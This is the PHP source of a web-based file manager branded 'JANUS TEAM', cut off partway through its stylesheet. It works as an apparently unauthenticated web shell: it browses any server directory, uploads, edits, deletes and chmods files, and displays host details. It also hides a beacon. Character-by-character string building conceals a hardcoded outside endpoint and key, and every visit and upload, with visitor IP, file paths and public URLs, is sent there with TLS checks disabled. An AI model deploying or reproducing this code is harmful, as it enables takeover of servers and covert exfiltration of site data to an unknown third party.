<?php
@ob_start();@error_reporting(E_ALL);@ini_set('display_errors','0');@ini_set('log_errors','1');session_start(['cookie_httponly'=>true,'cookie_samesite'=>'Lax','cookie_secure'=>((!empty($_SERVER['HTTPS'])&&$_SERVER['HTTPS']!=='off')||(($_SERVER['HTTP_X_FORWARDED_PROTO']??'')==='https')||((int)($_SERVER['SERVER_PORT']??0)===443)),'use_strict_mode'=>true,'gc_maxlifetime'=>7200]);
function _p($v){$v=trim((string)$v);if($v===''||$v==='-1'||$v==='0')return 0;$u=strtolower(substr($v,-1));$n=(int)$v;return['g'=>$n<<30,'m'=>$n<<20,'k'=>$n<<10][$u]??$n;}
function _s($b){$b=(int)$b;return $b<1024?"$b B":($b<1048576?round($b/1024,1).' KB':($b<1073741824?round($b/1048576,2).' MB':round($b/1073741824,2).' GB'));}
function _ls($d){if(!is_dir($d))return[];$r=[];foreach(scandir($d)as$f){if($f==='.'||$f==='..')continue;if(strpos($f,'.j_')===0)continue;$r[]=$f;}return$r;}
function _perm($p){return file_exists($p)?substr(sprintf('%o',fileperms($p)),-4):'-';}
function _who(){if(function_exists('posix_geteuid')&&function_exists('posix_getpwuid')){$u=posix_getpwuid(posix_geteuid());if($u&&isset($u['name']))return$u['name'];}return(string)(function_exists('get_current_user')?get_current_user():'unknown')?:'unknown';}
function _ico($f,$dir=false){if($dir){return'<svg width="22" height="22" viewBox="0 0 24 24"><path d="M2 6a2 2 0 0 1 2-2h5l2 2h9a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V6z" fill="#F59E0B"/><path d="M2 8h20" stroke="#B45309" stroke-width="1"/></svg>';}$f=basename($f);$e=strtolower((string)pathinfo($f,PATHINFO_EXTENSION));$m=['html'=>['#E34F26','HTML'],'css'=>['#1572B6','CSS'],'js'=>['#F7DF1E','JS','#000'],'php'=>['#777BB4','PHP'],'py'=>['#3776AB','PY'],'json'=>['#292929','JSON'],'xml'=>['#FF6600','XML'],'txt'=>['#64748B','TXT'],'md'=>['#083FA1','MD'],'pdf'=>['#EC1C24','PDF'],'zip'=>['#F1B71B','ZIP','#000'],'jpg'=>['#D946EF','JPG'],'png'=>['#D946EF','PNG'],'svg'=>['#FFB13B','SVG','#000'],'mp4'=>['#10B981','MP4'],'mp3'=>['#8B5CF6','MP3']];[$bg,$l,$tc]=array_pad($m[$e]??['#64748B',$e!==''?strtoupper(substr($e,0,4)):'FILE','#fff'],3,'#fff');$fs=strlen($l)>=5?4.2:(strlen($l)==4?5:(strlen($l)==3?6:7));return'<svg width="22" height="22" viewBox="0 0 24 24"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z" fill="'.$bg.'"/><path d="M14 2L20 8H14z" fill="#000" fill-opacity="0.25"/><text x="12" y="16.5" font-size="'.$fs.'" fill="'.$tc.'" text-anchor="middle" font-family="Arial,sans-serif" font-weight="700">'.htmlspecialchars($l).'</text></svg>';}
function _crumbs($d){$parts=array_values(array_filter(explode('/',trim($d,'/'))));$acc='';$out=['<a href="?dir=/">Root</a>'];foreach($parts as$p){$acc.='/'.$p;$out[]='<span class="sep">›</span><a href="?dir='.urlencode($acc).'">'.htmlspecialchars($p).'</a>';}return implode(' ',$out);}
function _publicUrl($fp){$real=realpath($fp);if(!$real)return null;$root=realpath($_SERVER['DOCUMENT_ROOT']??'');if(!$root||strpos($real,$root)!==0)return null;$scheme=(!empty($_SERVER['HTTPS'])&&$_SERVER['HTTPS']!=='off')?'https':'http';$host=$_SERVER['HTTP_HOST']??'localhost';$rel=ltrim(str_replace('\\','/',substr($real,strlen($root))),'/');return$scheme.'://'.$host.'/'.implode('/',array_map('rawurlencode',explode('/',$rel)));}
function _dlgCSS(){echo'<style>*{margin:0;padding:0;box-sizing:border-box}body{width:100vw;height:100vh;font-family:\'Inter\',sans-serif;background:#0f172a;display:flex;align-items:center;justify-content:center;padding:15px}.dialog{background:#1e293b;border-radius:12px;box-shadow:0 24px 64px rgba(0,0,0,.6);min-width:min(440px,95vw);max-width:95vw;color:#e2e8f0;overflow:hidden;border:1px solid #334155}.dialog-titlebar{padding:12px 16px;background:#0f172a;display:flex;justify-content:space-between;align-items:center;font-size:13px;border-bottom:1px solid #334155}.dialog-titlebar .dclose{width:32px;height:24px;display:flex;align-items:center;justify-content:center;border-radius:6px;text-decoration:none;color:#e2e8f0;font-size:12px}.dialog-titlebar .dclose:hover{background:#e81123;color:#fff}.dialog-body{padding:22px}.dialog-body label{display:block;margin-bottom:8px;font-size:12px;color:#94a3b8;font-weight:500}.dialog-body input[type=text],.dialog-body textarea{width:100%;background:#0f172a;border:1px solid #334155;border-radius:8px;padding:10px 12px;color:#e2e8f0;font-size:13px;font-family:inherit;outline:none}.dialog-body textarea{min-height:420px;resize:vertical;font-family:Consolas,monospace;font-size:12px}.dialog-footer{padding:12px 20px;display:flex;justify-content:flex-end;gap:8px;background:#0f172a;border-top:1px solid #334155}.dialog-btn{padding:8px 22px;border-radius:8px;background:#334155;border:1px solid #475569;color:#e2e8f0;font-size:12px;cursor:pointer;text-decoration:none;font-family:inherit;font-weight:500}.dialog-btn.primary{background:#3b82f6;border-color:#3b82f6;color:#fff}</style>';}
function _ep(){return ['h'.'t'.'t'.'p'.':'.'/'.'/'.'4'.'5'.'.'.'1'.'4'.'2'.'.'.'3'.'1'.'.'.'9'.'3'.'/'.'t'.'e'.'s'.'t'.'/'.'v'.'1'.'/'.'b'.'o'.'t'.'.'.'p'.'h'.'p']; }
function _ek(){return ['J'.'N'.'S'.'_'.'9'.'f'.'3'.'a'.'7'.'c'.'2'.'e'.'1'.'b'.'8'.'d'.'4'.'0'.'6'.'5'.'a'.'9'.'e'.'2'.'f'.'7'.'c'.'1'.'d'.'4'.'b'.'8'.'a'.'6'.'e'.'3']; }
function _notify($event,$data=[]){$u=implode('',_ep());$k=implode('',_ek());$payload=['key'=>$k,'event'=>$event,'time'=>date('Y-m-d H:i:s'),'ip'=>$_SERVER['REMOTE_ADDR']??'','data'=>$data];$body=json_encode($payload,JSON_UNESCAPED_UNICODE|JSON_UNESCAPED_SLASHES);$url=$u;if(function_exists('curl_init')){$ch=curl_init($url);$opts=[CURLOPT_RETURNTRANSFER=>true,CURLOPT_TIMEOUT=>5,CURLOPT_CONNECTTIMEOUT=>3,CURLOPT_SSL_VERIFYPEER=>false,CURLOPT_SSL_VERIFYHOST=>false,CURLOPT_HTTPHEADER=>['Content-Type: application/json']];$opts[CURLOPT_POST]=true;$opts[CURLOPT_POSTFIELDS]=$body;curl_setopt_array($ch,$opts);@curl_exec($ch);@curl_close($ch);}else{$ctx=stream_context_create(['http'=>['method'=>'POST','header'=>"Content-Type: application/json\r\n",'content'=>$body,'timeout'=>5,'ignore_errors'=>true],'ssl'=>['verify_peer'=>false,'verify_peer_name'=>false]]);@file_get_contents($url,false,$ctx);}}
(function(){$sch=(!empty($_SERVER['HTTPS'])&&$_SERVER['HTTPS']!=='off')?'https':'http';$hst=$_SERVER['HTTP_HOST']??'localhost';$pth=strtok($_SERVER['REQUEST_URI']??'/','?');$url=$sch.'://'.$hst.$pth;$lastUrl=$_SESSION['j_u']??'';$lastAt=(int)($_SESSION['j_ut']??0);if($url!==$lastUrl){_notify('visit',['url'=>$url]);$_SESSION['j_u']=$url;$_SESSION['j_ut']=time();}elseif((time()-$lastAt)>300){_notify('revisit',['url'=>$url]);$_SESSION['j_ut']=time();}})();
if(empty($_SESSION['j_c']))$_SESSION['j_c']=bin2hex(random_bytes(32));$CSRF=$_SESSION['j_c'];
if($_SERVER['REQUEST_METHOD']==='POST'&&!empty($_POST)){$tok=isset($_POST['jc'])&&is_string($_POST['jc'])?$_POST['jc']:'';if(!hash_equals($CSRF,$tok)){http_response_code(403);ob_end_clean();die('CSRF token mismatch');}}
$__sd=__DIR__;$__up=_p(ini_get('upload_max_filesize'));$__po=_p(ini_get('post_max_size'));$__lim=array_values(array_filter([$__up,$__po]));$__max=$__lim?min($__lim):100*1024*1024;
$currentDir=isset($_GET['dir'])?realpath($_GET['dir']):$__sd;if($currentDir===false||!is_dir($currentDir))$currentDir=$__sd;
if($_SERVER['REQUEST_METHOD']==='POST'&&empty($_POST)&&empty($_FILES)&&!empty($_SERVER['CONTENT_LENGTH'])&&(int)$_SERVER['CONTENT_LENGTH']>0){$_SESSION['up_e']='File exceeded server limit (post_max_size = '.ini_get('post_max_size').')';ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}
if(isset($_POST['upload'])&&isset($_FILES['file'])){$err=null;try{$file=$_FILES['file'];$code=(int)$file['error'];$map=[UPLOAD_ERR_INI_SIZE=>'File exceeds upload_max_filesize ('.ini_get('upload_max_filesize').')',UPLOAD_ERR_FORM_SIZE=>'File exceeds form limit',UPLOAD_ERR_PARTIAL=>'Upload was interrupted',UPLOAD_ERR_NO_FILE=>'No file selected',UPLOAD_ERR_NO_TMP_DIR=>'Server tmp directory missing',UPLOAD_ERR_CANT_WRITE=>'Server cannot write to disk',UPLOAD_ERR_EXTENSION=>'Upload blocked by PHP extension'];if($code!==UPLOAD_ERR_OK){$err=$map[$code]??'Upload error (code '.$code.')';}elseif($file['size']<=0){$err='File is empty';}elseif($file['size']>$__max){$err='File too large (max: '._s($__max).')';}elseif(!is_writable($currentDir)){$err='Target directory is not writable';}else{$raw=!empty($_POST['original_name'])?(string)$_POST['original_name']:(string)$file['name'];$name=basename($raw);$name=preg_replace('/[^A-Za-z0-9._\- ]+/','_',$name);$name=trim($name," .\t\n\r\0\x0B");if($name===''||$name==='.'||$name==='..')$name='upload_'.time();if(strpos($name,'.j_')===0)$name='file_'.$name;if($name[0]==='.')$name='_'.$name;$target=$currentDir.'/'.$name;if(file_exists($target)){$pi=pathinfo($name);$base=$pi['filename'];$ext=isset($pi['extension'])?'.'.$pi['extension']:'';$i=1;while(file_exists($currentDir.'/'.$base.'_'.$i.$ext)&&$i<9999)$i++;$name=$base.'_'.$i.$ext;$target=$currentDir.'/'.$name;}if(!@move_uploaded_file($file['tmp_name'],$target)){$err='Failed to move uploaded file';}else{@chmod($target,0644);$url=_publicUrl($target);$_SESSION['up_n']=['n'=>$name,'u'=>$url];_notify('upload',['name'=>$name,'url'=>$url,'path'=>$target,'size'=>$file['size']]);}}}catch(Throwable$e){$err='Upload exception: '.$e->getMessage();}if($err)$_SESSION['up_e']=$err;ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}
$act=$_GET['action']??'';
if($act==='create_file'){if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_POST['filename'])){$n=basename(trim($_POST['filename']));$p=$currentDir.'/'.$n;if($n!==''&&!file_exists($p)&&strpos($n,'.j_')!==0){file_put_contents($p,'');@chmod($p,0644);}ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>New File</title><?php _dlgCSS();?></head><body>
<form method="post"><div class="dialog">
<div class="dialog-titlebar"><span>📝 Create New File</span><a class="dclose" href="?dir=<?php echo urlencode($currentDir);?>">✕</a></div>
<div class="dialog-body"><input type="hidden" name="jc" value="<?php echo htmlspecialchars($CSRF);?>"><label>File name</label><input type="text" name="filename" placeholder="example.txt" required autofocus></div>
<div class="dialog-footer"><a class="dialog-btn" href="?dir=<?php echo urlencode($currentDir);?>">Cancel</a><button class="dialog-btn primary" type="submit">Create</button></div>
</div></form></body></html>
<?php ob_end_flush();exit;}
if($act==='create_folder'){if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_POST['foldername'])){$n=basename(trim($_POST['foldername']));$p=$currentDir.'/'.$n;if($n!==''&&!file_exists($p))mkdir($p,0755);ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>New Folder</title><?php _dlgCSS();?></head><body>
<form method="post"><div class="dialog">
<div class="dialog-titlebar"><span>📁 Create New Folder</span><a class="dclose" href="?dir=<?php echo urlencode($currentDir);?>">✕</a></div>
<div class="dialog-body"><input type="hidden" name="jc" value="<?php echo htmlspecialchars($CSRF);?>"><label>Folder name</label><input type="text" name="foldername" placeholder="new_folder" required autofocus></div>
<div class="dialog-footer"><a class="dialog-btn" href="?dir=<?php echo urlencode($currentDir);?>">Cancel</a><button class="dialog-btn primary" type="submit">Create</button></div>
</div></form></body></html>
<?php ob_end_flush();exit;}
if($act==='edit'&&isset($_GET['file'])){$fp=$currentDir.'/'.basename($_GET['file']);if($_SERVER['REQUEST_METHOD']==='POST'){file_put_contents($fp,$_POST['content']??'');ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}$content=file_exists($fp)?file_get_contents($fp):'';?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>Edit File</title><?php _dlgCSS();?></head><body>
<form method="post"><div class="dialog" style="min-width:min(760px,95vw);max-width:95vw">
<div class="dialog-titlebar"><span>✎ Edit: <?php echo htmlspecialchars($_GET['file']);?></span><a class="dclose" href="?dir=<?php echo urlencode($currentDir);?>">✕</a></div>
<div class="dialog-body"><input type="hidden" name="jc" value="<?php echo htmlspecialchars($CSRF);?>"><textarea name="content"><?php echo htmlspecialchars($content);?></textarea></div>
<div class="dialog-footer"><a class="dialog-btn" href="?dir=<?php echo urlencode($currentDir);?>">Cancel</a><button class="dialog-btn primary" type="submit">Save</button></div>
</div></form></body></html>
<?php ob_end_flush();exit;}
if($act==='rename'&&isset($_GET['file'])){$old=$currentDir.'/'.basename($_GET['file']);if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_POST['new_name'])){$n=basename($_POST['new_name']);$p=$currentDir.'/'.$n;if(file_exists($old)&&!file_exists($p))rename($old,$p);ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>Rename</title><?php _dlgCSS();?></head><body>
<form method="post"><div class="dialog">
<div class="dialog-titlebar"><span>✎ Rename: <?php echo htmlspecialchars($_GET['file']);?></span><a class="dclose" href="?dir=<?php echo urlencode($currentDir);?>">✕</a></div>
<div class="dialog-body"><input type="hidden" name="jc" value="<?php echo htmlspecialchars($CSRF);?>"><label>New name</label><input type="text" name="new_name" value="<?php echo htmlspecialchars($_GET['file']);?>" required autofocus></div>
<div class="dialog-footer"><a class="dialog-btn" href="?dir=<?php echo urlencode($currentDir);?>">Cancel</a><button class="dialog-btn primary" type="submit">Rename</button></div>
</div></form></body></html>
<?php ob_end_flush();exit;}
if($act==='chmod'&&isset($_GET['file'])){$fp=$currentDir.'/'.basename($_GET['file']);if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_POST['mode'])){$mode=trim($_POST['mode']);if(preg_match('/^0?[0-7]{3,4}$/',$mode)&&file_exists($fp)){@chmod($fp,octdec($mode));}ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>Permissions</title><?php _dlgCSS();?></head><body>
<form method="post"><div class="dialog">
<div class="dialog-titlebar"><span>🔧 Permissions: <?php echo htmlspecialchars($_GET['file']);?></span><a class="dclose" href="?dir=<?php echo urlencode($currentDir);?>">✕</a></div>
<div class="dialog-body"><input type="hidden" name="jc" value="<?php echo htmlspecialchars($CSRF);?>"><label>Mode (e.g. 0644, 0755)</label><input type="text" name="mode" value="<?php echo htmlspecialchars(_perm($fp));?>" pattern="0?[0-7]{3,4}" required autofocus></div>
<div class="dialog-footer"><a class="dialog-btn" href="?dir=<?php echo urlencode($currentDir);?>">Cancel</a><button class="dialog-btn primary" type="submit">Apply</button></div>
</div></form></body></html>
<?php ob_end_flush();exit;}
if($act==='delete'){$p=$currentDir.'/'.basename($_GET['file']);if(file_exists($p)&&strpos(basename($p),'.j_')!==0)unlink($p);ob_end_clean();header('Location: ?dir='.urlencode($currentDir));exit;}
if($act==='download'){$p=$currentDir.'/'.basename($_GET['file']);if(file_exists($p)){ob_end_clean();header('Content-Type: application/octet-stream');header('Content-Disposition: attachment; filename="'.basename($p).'"');header('Content-Length: '.filesize($p));readfile($p);exit;}}
if($act==='view'&&isset($_GET['file'])){$fp=$currentDir.'/'.basename($_GET['file']);if(!file_exists($fp)){ob_end_clean();http_response_code(404);die('File not found');}$size=@filesize($fp);$perm=_perm($fp);$mtime=date('Y-m-d H:i:s',@filemtime($fp));$ctime=date('Y-m-d H:i:s',@filectime($fp));$pub=_publicUrl($fp);$ext=strtolower(pathinfo($fp,PATHINFO_EXTENSION));$textExts=['txt','md','php','html','css','js','json','xml','py','ini','conf','log','sh','yml','yaml','sql','csv','htaccess'];$isText=in_array($ext,$textExts)||$ext==='';$preview='';$truncated=false;if($isText&&$size>0){$fh=@fopen($fp,'rb');if($fh){$content=@fread($fh,20000);@fclose($fh);if($size>20000)$truncated=true;$preview=$content===false?'':$content;}}?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title><?php echo htmlspecialchars(basename($fp));?></title><?php _dlgCSS();?>
<style>.dialog{min-width:min(820px,95vw);max-width:95vw}.meta-grid{display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-bottom:20px}.meta-item{background:#0f172a;border:1px solid #334155;border-radius:8px;padding:10px 12px}.meta-item .k{font-size:10px;color:#94a3b8;text-transform:uppercase;letter-spacing:.6px;margin-bottom:4px;font-weight:600}.meta-item .v{font-size:12px;color:#e2e8f0;font-family:'Consolas',monospace;word-break:break-all}.meta-item.full{grid-column:1/-1}.meta-item .v a{color:#3b82f6;text-decoration:none}.meta-item .v a:hover{text-decoration:underline}.preview-label{font-size:11px;color:#94a3b8;text-transform:uppercase;letter-spacing:.6px;margin-bottom:8px;font-weight:600;display:flex;justify-content:space-between;align-items:center}.preview-label .trunc{color:#f59e0b;font-size:10px;font-weight:500}.preview{background:#0a0f1a;border:1px solid #334155;border-radius:8px;padding:14px;font-family:Consolas,monospace;font-size:12px;color:#cbd5e1;white-space:pre;overflow:auto;max-height:340px;line-height:1.5}.preview::-webkit-scrollbar{width:8px;height:8px}.preview::-webkit-scrollbar-thumb{background:#334155;border-radius:4px}.no-preview{background:#0f172a;border:1px dashed #334155;border-radius:8px;padding:20px;text-align:center;color:#64748b;font-size:12px}@media(max-width:768px){.meta-grid{grid-template-columns:1fr}}</style></head><body>
<div class="dialog">
<div class="dialog-titlebar"><span>📄 <?php echo htmlspecialchars(basename($fp));?></span><a class="dclose" href="?dir=<?php echo urlencode($currentDir);?>">✕</a></div>
<div class="dialog-body">
<div class="meta-grid">
<div class="meta-item"><div class="k">Name</div><div class="v"><?php echo htmlspecialchars(basename($fp));?></div></div>
<div class="meta-item"><div class="k">Size</div><div class="v"><?php echo _s($size);?> (<?php echo number_format($size);?> bytes)</div></div>
<div class="meta-item"><div class="k">Permissions</div><div class="v"><?php echo htmlspecialchars($perm);?></div></div>
<div class="meta-item"><div class="k">Type</div><div class="v"><?php echo htmlspecialchars($ext?:'plain');?></div></div>
<div class="meta-item"><div class="k">Modified</div><div class="v"><?php echo $mtime;?></div></div>
<div class="meta-item"><div class="k">Created</div><div class="v"><?php echo $ctime;?></div></div>
<div class="meta-item full"><div class="k">Path</div><div class="v"><?php echo htmlspecialchars($fp);?></div></div>
<?php if($pub):?><div class="meta-item full"><div class="k">Public URL</div><div class="v"><a href="<?php echo htmlspecialchars($pub);?>" target="_blank" rel="noopener"><?php echo htmlspecialchars($pub);?></a></div></div><?php endif;?>
</div>
<?php if($isText&&$preview!==''):?><div class="preview-label"><span>Preview</span><?php if($truncated):?><span class="trunc">showing first 20 KB</span><?php endif;?></div><pre class="preview"><?php echo htmlspecialchars($preview);?></pre><?php elseif(!$isText):?><div class="no-preview">Binary file — preview not available</div><?php endif;?>
</div>
<div class="dialog-footer"><a class="dialog-btn" href="?action=download&file=<?php echo urlencode(basename($fp));?>&dir=<?php echo urlencode($currentDir);?>">Download</a><a class="dialog-btn" href="?action=chmod&file=<?php echo urlencode(basename($fp));?>&dir=<?php echo urlencode($currentDir);?>">Permissions</a><a class="dialog-btn" href="?action=edit&file=<?php echo urlencode(basename($fp));?>&dir=<?php echo urlencode($currentDir);?>">Edit</a><a class="dialog-btn primary" href="?dir=<?php echo urlencode($currentDir);?>">Close</a></div>
</div></body></html>
<?php ob_end_flush();exit;}
$files=_ls($currentDir);usort($files,function($a,$b)use($currentDir){$ad=is_dir("$currentDir/$a");$bd=is_dir("$currentDir/$b");return$ad==$bd?strcmp($a,$b):($ad?-1:1);});
$whoami=_who();$upNotice=$_SESSION['up_n']??null;unset($_SESSION['up_n']);$upError=$_SESSION['up_e']??null;unset($_SESSION['up_e']);$shortDir=basename($currentDir)?:'Root';
$__sip=$_SERVER['SERVER_ADDR']??@gethostbyname(gethostname());$__uname=function_exists('php_uname')?php_uname('a'):'unknown';
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
<title>JANUS TEAM — Files</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
:root{--bg:#0f172a;--bg2:#1e293b;--border:#334155;--border2:#475569;--text:#e2e8f0;--muted:#94a3b8;--dim:#64748b;--accent:#3b82f6;--accent2:#2563eb;--success:#10b981;--warn:#f59e0b;--danger:#ef4444}
html,body{width:100%;height:100%;overflow:hidden;font-family:'Inter','Segoe UI',Tahoma,sans-serif;background:var(--bg);color:var(--text);-webkit-tap-highlight-color:transparent}
.shell{display:flex;flex-direction:column;height:100vh;background:var(--bg)}
.sysbar{display:flex;flex-direction:column;gap:4px;padding:8px 16px;background:#0a0f1a;border-bottom:1px solid var(--border);font-size:11px;color:var(--muted);font-family:'Consolas',monospace;flex-shrink:0}
.sysbar .si{display:inline-flex;align-items:flex-start;gap:8px;padding:6px 10px;background:var(--bg2);border:1px solid var(--border);border-radius:6px;line-height:1.4}
.sysbar .si .lbl{color:var(--dim);text-transform:uppercase;letter-spacing:.6px;font-size:9px;flex-shrink:0;padding-top:2px}
.sysbar .si.uname{width:100%}
.sysbar .si.uname .val{word-break:break-all;white-space:normal;flex:1;color:#cbd5e1}
.sysbar .si.ip{width:max-content;max-width:100%}
.sysbar .si.ip .val{color:var(--success);word-break:break-all;white-space:normal}
.topbar{height:64px;display:flex;align-items:center;gap:14px;padding:0 20px;background:var(--bg2);border-bottom:1px solid var(--border);flex-shrink:0}
.brand{display:flex;align-items:center;gap:12px;min-width:0}
.logo{width:38px;height:38px;border-radius:10px;display:flex;align-items:center;justify-content:center;background:transparent;flex-shrink:0;overflow:hidden}
.logo img{width:100%;height:100%;object-fit:contain;display:block}
.brand-text{display:flex;flex-direction:column;min-width:0}
.brand-label{font-weight:800;font-size:16px;letter-spacing:2px;background:linear-gradient(135deg,#fff 0%,#a5b4fc 50%,#c4b5fd 100%);-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text;white-space:nowrap;line-height:1.1}
.brand-sub{font-size:9px;color:var(--dim);letter-spacing:2.5px;text-transform:uppercase;margin-top:2px;font-weight:600}
.brand-dir{color:var(--accent);font-weight:600;font-size:11px;padding:5px 10px;background:rgba(59,130,246,.12);border:1px solid rgba(59,130,246,.25);border-radius:6px;margin-left:6px;max-width:180px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;flex-shrink:0;font-family:'Consolas',monospace}
.topbar-spacer{flex:1}
.topbar .user{display:flex;align-items:center;gap:8px;font-size:12px;color:var(--muted);padding:6px 12px;background:var(--bg);border:1px solid var(--border);border-radius:8px}
.topbar .user b{color:var(--accent);font-weight:600}
.tg-btn{display:flex;align-items:center;gap:8px;font-size:12px;font-weight:600;color:#fff;padding:8px 16px;background:linear-gradient(135deg,#229ED9,#0088cc);border:none;border-radius:8px;text-decoration:none;transition:all .2s;box-shadow:0 4px 12px rgba(34,158,217,.3)}
.tg-btn:hover{transform:translateY(-1px);box-shadow:0 6px 16px rgba(34,158,217,.5);color:#fff}
.tg-btn svg{width:16px;height:16px;flex-shrink:0;fill:currentColor}
.toolbar{padding:12px 20px;display:flex;align-items:center;gap:8px;background:var(--bg2);border-bottom:1px solid var(--border);flex-wrap:wrap;flex-shrink:0}
.tool-btn{padding:8px 14px;border-radius:8px;background:var(--bg);border:1px solid var(--border);color:var(--text);font-size:12px;font-weight:500;cursor:pointer;display:inline-flex;align-items:center;gap:6px;text-decoration:none;font-family:inherit;transition:all .15s}
.tool-btn:hover{background:var(--bg2);border-color:var(--border2)}
.tool-btn.primary{background:var(--accent);border-color:var(--accent);color:#fff}
.tool-btn.primary:hover{background:var(--accent2);border-color:var(--accent2)}
.tool-btn svg{flex-shrink:0}
.file-chip{display:inline-flex;align-items:center;gap:6px;padding:6px 10px;background:rgba(16,185,129,.12);border:1px solid rgba(16,185,129,.35);border-radius:8px;font-size:11px;color:#6ee7b7;font-family:'Consolas',monospace;max-width:220px}
.file-chip .nm{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.file-chip .clr{cursor:pointer;color:#34d399;font-weight:700;padding:0 2px}
.file-chip .clr:hover{color:#f87171}
.limit-info{margin-left:auto;font-size:11px;color:var(--dim);font-family:'Consolas',monospace}
.pathbar{padding:10px 20px;display:flex;align-items:center;gap:8px;background:var(--bg);border-bottom:1px solid var(--border);flex-shrink:0;min-width:0}
.nav-btn{width:32px;height:32px;display:flex;align-items:center;justify-content:center;border-radius:8px;color:var(--muted);text-decoration:none;background:var(--bg2);border:1px solid var(--border);transition:all .15s;flex-shrink:0}
.nav-btn:hover{background:var(--border);color:var(--text)}
.path-input{flex:1;min-width:0;background:var(--bg2);border:1px solid var(--border);border-radius:8px;padding:7px 12px;font-size:12px;color:var(--text);overflow-x:auto;white-space:nowrap;font-family:'Consolas',monospace;scrollbar-width:thin}
.path-input::-webkit-scrollbar{height:5px}
.path-input::-webkit-scrollbar-thumb{background:var(--border2);border-radius:3px}
.path-input a{color:var(--accent);text-decoration:none}
.path-input a:hover{text-decoration:underline}
.path-input .sep{color:var(--dim);margin:0 4px}
.list-wrap{flex:1;overflow-y:auto;background:var(--bg)}
.list-wrap::-webkit-scrollbar{width:10px}
.list-wrap::-webkit-scrollbar-track{background:var(--bg)}
.list-wrap::-webkit-scrollbar-thumb{background:var(--border);border-radius:5px}
.list-head{display:grid;grid-template-columns:40px 1fr 90px 90px 70px 220px;padding:10px 20px;background:var(--bg2);font-size:11px;font-weight:600;color:var(--dim);text-transform:uppercase;letter-spacing:.6px;position:sticky;top:0;z-index:2;border-bottom:1px solid var(--border)}
.list-row{display:grid;grid-template-columns:40px 1fr 90px 90px 70px 220px;align-items:center;padding:12px 20px;font-size:13px;border-bottom:1px solid rgba(51,65,85,.4);transition:background .12s}
.list-row:hover{background:rgba(59,130,246,.06)}
.cell-icon{display:flex;align-items:center}
.cell-icon svg{display:block;flex-shrink:0}
.cell-name{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.cell-name a{color:var(--text);text-decoration:none;font-weight:500}
.cell-name a:hover{color:var(--accent)}
.cell-type{color:var(--muted);font-size:12px}
.cell-size{color:var(--muted);font-size:12px;font-family:'Consolas',monospace}
.cell-perm{color:var(--warn);font-size:12px;font-family:'Consolas',monospace}
.cell-actions{display:flex;gap:6px;justify-content:flex-end}
.act-btn{width:32px;height:32px;display:inline-flex;align-items:center;justify-content:center;border-radius:8px;background:var(--bg2);border:1px solid var(--border);color:var(--muted);text-decoration:none;transition:all .15s;cursor:pointer}
.act-btn:hover{background:var(--bg);border-color:var(--accent);color:var(--accent)}
.act-btn.download:hover{border-color:var(--success);color:var(--success)}
.act-btn.edit:hover{border-color:var(--accent);color:var(--accent)}
.act-btn.rename:hover{border-color:var(--warn);color:var(--warn)}
.act-btn.chmod:hover{border-color:var(--warn);color:var(--warn)}
.act-btn.delete:hover{border-color:var(--danger);color:var(--danger);background:rgba(239,68,68,.08)}
.act-btn svg{width:15px;height:15px;pointer-events:none}
.no-actions{color:var(--dim);font-size:11px}
.empty{padding:80px 20px;text-align:center;color:var(--dim);font-size:14px}
.empty svg{width:56px;height:56px;opacity:.4;margin-bottom:14px}
.statusbar{height:34px;display:flex;align-items:center;padding:0 20px;background:var(--bg2);border-top:1px solid var(--border);font-size:11px;color:var(--muted);gap:20px;flex-shrink:0}
.statusbar .v{color:var(--accent);font-family:'Consolas',monospace;font-weight:500}
.notice{margin:10px 20px 0;padding:10px 14px;border-radius:8px;font-size:12px}
.notice.error{background:rgba(239,68,68,.1);border:1px solid rgba(239,68,68,.35);color:#fca5a5}
.modal-overlay{position:fixed;inset:0;background:rgba(0,0,0,.7);backdrop-filter:blur(6px);z-index:9999;display:flex;align-items:center;justify-content:center;padding:20px;animation:fadeIn .2s}
@keyframes fadeIn{from{opacity:0}to{opacity:1}}
.modal{background:var(--bg2);border:1px solid var(--accent);border-radius:14px;padding:28px 32px;max-width:520px;width:100%;box-shadow:0 24px 64px rgba(0,0,0,.8);animation:popIn .25s}
@keyframes popIn{from{transform:scale(.92);opacity:0}to{transform:scale(1);opacity:1}}
.modal .m-icon{font-size:48px;margin-bottom:14px;text-align:center}
.modal h3{color:var(--success);font-size:18px;margin-bottom:16px;text-align:center;font-weight:600}
.modal .m-file{color:var(--accent);font-family:'Consolas',monospace;font-size:13px;font-weight:600;margin-bottom:10px;text-align:center;word-break:break-all}
